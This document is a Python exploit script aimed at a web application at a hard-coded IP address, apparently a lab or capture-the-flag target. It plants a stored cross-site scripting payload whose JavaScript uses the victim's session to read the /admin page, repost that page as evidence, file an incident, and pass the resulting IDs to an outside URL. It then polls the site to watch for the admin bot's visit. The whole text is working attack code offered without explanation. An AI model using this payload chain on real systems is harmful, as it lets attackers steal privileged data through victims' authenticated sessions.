import json, time, re, urllib.request, urllib.error, urllib.parse

B = 'http://89.108.127.99:15248'
JS = ("fetch('/admin',{credentials:'include'}).then(function(r){return r.text()}).then(function(t){"
      "var b='html='+encodeURIComponent('<pre>'+t.slice(0,18000)+'</pre>');"
      "return fetch('/evidence',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:b,credentials:'include'})"
      ".then(function(r){return r.text()}).then(function(h){"
      "var m=h.match(/EV-[a-f0-9]+/);var ev=m?m[0]:'';"
      "var b2='bank=Exfil&subject=exfil&note='+encodeURIComponent('EXFIL '+ev)+'&evidence_url='+encodeURIComponent('/evidence/'+ev);"
      "return fetch('/submit',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:b2,credentials:'include'})"
      ".then(function(r){return r.text()}).then(function(h2){"
      "var m2=h2.match(/INC-[a-f0-9]+/);"
      "return fetch('/evidence/reference',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'url='+encodeURIComponent('https://example.com/?inc='+(m2?m2[0]:'')+'&ev='+ev),credentials:'include'});"
      "})})})")
payload = '<html><body><script>' + JS + '</script></body></html>'


def post(path, fields):
    data = urllib.parse.urlencode(fields).encode()
    r = urllib.request.Request(B + path, data=data, headers={'Content-Type': 'application/x-www-form-urlencoded'})
    with urllib.request.urlopen(r, timeout=20) as resp:
        return resp.status, resp.read().decode('utf-8', 'replace')


st, h = post('/evidence', {'html': payload})
ev = re.search(r'EV-[a-f0-9]+', h)
ev = ev.group(0) if ev else None
print('payload artifact', st, ev)
st, h = post('/submit', {'bank': 'TestBank', 'subject': 'xss-chain', 'note': 'chain probe', 'evidence_url': '/evidence/' + ev})
inc = re.search(r'INC-[a-f0-9]+', h)
print('incident', st, inc.group(0) if inc else None)
t0 = time.time()
seen = set()
while time.time() - t0 < 210:
    with urllib.request.urlopen(B + '/evidence', timeout=15) as resp:
        page = resp.read().decode('utf-8', 'replace')
    ids = set(re.findall(r'(?:EV|RF)-[a-f0-9]+', page))
    new = ids - seen
    if new:
        print(f't={time.time()-t0:5.1f} LIST NEW: {sorted(new)}')
        seen = ids
    time.sleep(10)
print('list ids final:', sorted(seen))
print('DONE')
